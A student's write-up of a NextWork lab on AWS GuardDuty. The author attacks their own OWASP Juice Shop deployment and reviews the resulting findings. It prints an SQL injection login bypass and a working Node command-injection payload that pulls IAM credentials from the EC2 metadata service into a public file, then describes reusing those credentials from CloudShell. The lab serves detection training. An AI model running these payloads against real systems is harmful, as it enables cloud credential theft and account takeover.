<img src="https://cdn.prod.website-files.com/677c400686e724409a5a7409/6790ad949cf622dc8dcd9fe4_nextwork-logo-leather.svg" alt="NextWork" width="300" />

# Threat Detection with GuardDuty

**Project Link:** [View Project](http://learn.nextwork.org/projects/aws-security-guardduty)

**Author:** Sumant J  
**Email:** sumantjadiyappagoudar@gmail.com

---

![Image](http://learn.nextwork.org/appreciative_indigo_fierce_coral/uploads/aws-security-guardduty_v1w2x3y4)

---

## Introducing Today's Project!

### Tools and concepts

The services I used were:-
Amazon GuardDuty
Amazon CloudFront
Amazon S3
AWS CloudFormation
OWASP Juice Shop

### Project reflection

This project took me approximately 2hrs

I did this project to learn about security in web apps and to learn about security analysis and detection

---

## Project Setup

In this CloudFormation template we are deploying a Web app infrastructure which includes EC2 instance which is responsible for being the engine for running the web app's files, processing requests from incoming traffic, and sending responses. There are also networking resources that are responsible for hosting this web app somewhere in the AWS environment. A CloudFront distribution is also deployed to speed up the delivery of your web app. Once web app is finished deploying, you'll notice that you can access your own web app from a public URL that anyone can visit. This CloudFormation template also launches an S3 bucket.

This bucket stores a text file named important-information.txt, which is meant to simulate sensitive data. Your web server (EC2 instance) has access to the objects in this bucket. The last is the GuardDuty which is a threat detection and monitoring.



We've deployed the web app with a CloudFormation template (instead of setting it up manually) so we have can start to hack it straight away. This lets you spend more time in GuardDuty and analyze whether it's picked up on your attacks.

AWS GuardDuty is a threat detection service, which means it helps you find potential security risks or attacks in your apps and AWS environment.

It uses machine learning to look for unusual activity in your AWS account, like your network traffic and CloudTrail activity logs. If it finds something suspicious, it will alert you so you can investigate.

![Image](http://learn.nextwork.org/appreciative_indigo_fierce_coral/uploads/aws-security-guardduty_n1o2p3q4)

---

## SQL Injection

SQL injection is a web vulnerability that happens when an attacker can insert malicious SQL code into an application's database queries. This can let them bypass authentication, steal data, or even change the database structure. What you've entered manipulates the SQL query used for login. The ' or 1=1;-- part makes the query always evaluate to true, which lets you avoid the authentication check.

My SQL injection attack involved ' or 1=1;-- which makes the query always evaluate to true, which lets you avoid the authentication check.

![Image](http://learn.nextwork.org/appreciative_indigo_fierce_coral/uploads/aws-security-guardduty_h1i2j3k4)

---

## Command Injection

Next, I used command injection, which is a JavaScript command that gives the web app server (i.e. the EC2 instance running your web app's code) a series of instructions. All together, these instructions fetch highly sensitive information (IAM credentials to your AWS environment) and stores them in a place where anyone on the internet can access it!

To run command injection, I entered this '#{global.process.mainModule.require('child_process').exec('CREDURL=http://169.254.169.254/latest/meta-data/iam/security-credentials/;TOKEN=`curl -X PUT "http://169.254.169.254/latest/api/token" -H "X-aws-ec2-metadata-token-ttl-seconds: 21600"` && CRED=$(curl -H "X-aws-ec2-metadata-token: $TOKEN" -s $CREDURL | echo $CREDURL$(cat) | xargs -n1 curl -H "X-aws-ec2-metadata-token: $TOKEN") && echo $CRED | json_pp >frontend/dist/frontend/assets/public/credentials.json')}' code in username section. 
This code sets up an address that points to a special service on AWS called the EC2 instance metadata service. It asks the metadata service service for a session token, which works like a visitor badge for the metadata service. You need this session token to read the metadata information insde. Then it steals the IAM credentials and saves it into a public JSON file.






![Image](http://learn.nextwork.org/appreciative_indigo_fierce_coral/uploads/aws-security-guardduty_t3u4v5w6)

---

## Attack Verification

To verify the attack's success, I accessed the URL that placed the stolen credentials into a file that’s easy to access through a URL within the Juice Shop app. These credentials, which are temporary AWS access keys, allow access to different AWS services. Start your answer with  The credentials page showed me the AccessKeyId and SecretAccessKey are your main keys for accessing AWS services. The Token adds extra security to your session and is used with your access keys. The Expiration tells you when your credentials will stop working. The Code and Type show the status and type of your credentials.

![Image](http://learn.nextwork.org/appreciative_indigo_fierce_coral/uploads/aws-security-guardduty_x7y8z9a0)

---

## Using CloudShell for Advanced Attacks

A useful way to create this outsider scenario is actually to use AWS CloudShell. When you use CloudShell, it doesn't just run commands under your main AWS account. Instead, AWS assigns the session a temporary AWS account with a different account ID than your main one. AWS does this to better monitor and log each command you run via CloudShell, linking them back to the specific session and user.

Because your CloudShell session is using a different account ID, imagine what might happen if you run commands using the stolen credentials. Alarm bells will go off for GuardDuty - another AWS account is using credentials that belong to your EC2 instance! That's definitely suspicious activity.

'wget' is a command-line tool used to download files from the internet. In this case, we're using it to download the credentials.json file from our web app and into the CloudShell environment. This means there's now a local file in CloudShell that contains the stolen credentials.
'cat' is used to display what's inside a file, while 'jq' is used to process JSON data. In this case, we're using both commands to tell CloudShell to display what's inside credentials.json, but use jq to process the JSON data inside to make it easier to read.



In AWS, a profile are settings and credentials you use to authenticate and access AWS services.
Each profile is made up of authentication information like your AWS access key, secret key, session token, and the AWS region you're working in.
You can have lots of different profiles stored on your computer or in an environment like AWS CloudShell, each configured for different accounts or permissions.
By default, AWS CloudShell uses a profile that takes all the permissions granted to the user you're logged into in the Management Console.
We're creating a new profile in CloudShell, called stolen, to use the stolen credentials we've extracted from our attack on the web application.
This lets us 'hack into' our AWS environment, and we'll have to see whether GuardDuty can pick up on the sneaky things we're about to do as a hacker

![Image](http://learn.nextwork.org/appreciative_indigo_fierce_coral/uploads/aws-security-guardduty_j9k0l1m2)

---

## GuardDuty's Findings

After performing the attack, GuardDuty reported a finding within 5 mins. The findings show 1 high severity attack and 1 low severity attack

GuardDuty's finding was called Credentials for the EC2 instance role GuardDuty-project-Sumant-TheRole-PWsr9Dxguaoe were used from a remote AWS account which means credentials created exclusively for an EC2 instance using instance role GuardDuty-project-Sumant-TheRole-PWsr9Dxguaoe have been used from a remote AWS account.

GuardDuty's detailed finding reported that the Resource affected, which tells us the attack used an IAM role to access our juice shop's S3 bucket. The Action, which tells us that an object (i.e. the important information text file) was retrieved.
The Location and IP address of the attacker, which would be a location in your AWS Region at the time of using CloudShell.



![Image](http://learn.nextwork.org/appreciative_indigo_fierce_coral/uploads/aws-security-guardduty_v1w2x3y4)

